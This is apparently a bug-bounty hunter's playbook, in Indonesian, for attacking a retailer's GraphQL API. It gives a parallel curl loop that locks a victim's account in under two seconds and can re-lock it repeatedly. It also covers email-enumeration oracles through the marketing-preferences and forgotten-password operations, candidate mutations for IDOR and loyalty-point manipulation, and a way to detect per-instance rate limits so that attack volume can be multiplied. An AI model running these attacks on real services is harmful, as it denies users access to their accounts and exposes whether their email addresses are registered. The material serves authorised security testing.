      
      ### Header auth non-Bearer `Authorization: Opaque <token>`
      
      App API THG menggunakan `Authorization: Opaque <hex-token>` alih-alih `Bearer` standar. Selalu periksa bundle JS / dokumentasi API untuk format header auth non-standar:
      ```bash
      grep -hEi 'Authorization":\s*["'"'"']?(Bearer|Opaque|Token|API|Key|Custom|JWT|Bot|Hash)' cache/js/*.js | sort -u
      ```
      Token yang diterbitkan untuk satu alur auth mungkin mengautentikasi terhadap endpoint sibling yang mengharapkan header non-standar — penggunaan ulang lintas-endpoint itulah yang membuatnya dapat dieksploitasi.
      
      ### Account-DoS via parallel-login (THG horizon — P3, berbayar)
      
      Mutation `login` GraphQL JAUH lebih efisien sebagai target parallel-login DoS daripada padanan REST karena:
      1. Rate limit per-IP dibagi dengan bucket GraphQL yang lebih luas (bucket weight `MARKETING_MATERIAL_SIGN_UP` pada THG ≈1000)
      2. Perutean LB per-instance berarti upaya paralel terbagi di beberapa instance
      3. Ambang lockout (~9-10 kegagalan) dapat dicapai dalam <2 detik
      
      ```bash
      # Lock target via parallel wrong-password [REDACTED]
      for i in 1..10; do
        curl https://horizon-api.www.<brand>.com/graphql \
        -d '{"query":"mutation { login(input: { username: \"<victim>\", password: [REDACTED] }) { error } }"}' &
        done
        wait
        # → 9× FAILED_LOGIN + 1× ACCOUNT_LOCKED in 1.9 sec
        ```
        
        Verifikasi dengan panggilan password benar → `error: "ACCOUNT_LOCKED"`. Verifikasi tidak ada email notifikasi terkirim (poll Resend `/emails/receiving`). Lockout bertahan ≥2 menit, sering 15-30. Pemulihan via `forgottenPassword` berfungsi tetapi penyerang dapat segera mengunci ulang → DoS persisten.
        
        ### Enumerasi email via dua operasi GraphQL independen
        
        THG horizon memiliki DUA vektor independen:
        1. **Query**: `accountCreationMarketingPreferences(email: String!)` mengembalikan enum `CUSTOMER_ALREADY_EXISTS` vs `DOES_NOT_RECEIVE_MARKETING_MATERIAL`
        2. **Mutation**: `forgottenPassword(input: { username })` mengembalikan `{success:true}` vs `{success:false, error:"USER_NOT_FOUND"}`
        
        Keduanya tanpa auth, tidak ada rate-limit pada level per-akun, keduanya berbagi bucket weight tinggi yang memungkinkan enumerasi stabil. Mengirim keduanya sebagai temuan terpisah menggandakan payout.
        
        ### Query GraphQL yang SELALU diintrospeksi (hasil tinggi terbukti)
        
        | Query/Mutation | Apa yang dicari |
        |---|---|
        | `accountCreationMarketingPreferences(email)` | Oracle enum keberadaan email |
        | `forgottenPassword(input)` | Oracle response keberadaan email (alternatif) |
        | `appSocialLogin(input, socialAuthenticationToken, missingInformation)` | Alur social-login dengan field missingInformation — kandidat mass-assignment |
        | `getAccountLinkingToken` / `linkAccounts(input)` | Penggabungan akun lintas-brand — primitive IDOR |
        | `redeemPoints(redemptionId)` | Finansial — manipulasi saldo poin |
        | `setLoyaltyOptIn(newValue)` | Toggle pendaftaran loyalty |
        | `__schema { types { name fields { name args { name type { name } } } } }` | Introspeksi penuh (masih berfungsi di banyak env prod) |
        
        ### Tanda rate-limit-leak per-instance
        
        Cari header response yang menamai instance backend:
        ```
        extensions.server: PRODUCTION-F-LFBZ5
        X-Server-Instance: PRODUCTION-F-NNMBH
        X-Backend-Server: prod-instance-3
        ```
        Nilai berbeda di seluruh burst paralel → rate-limit per-instance terkonfirmasi → semua temuan rate-limit per-IP mendapat anggaran eksploitasi N× nominal.
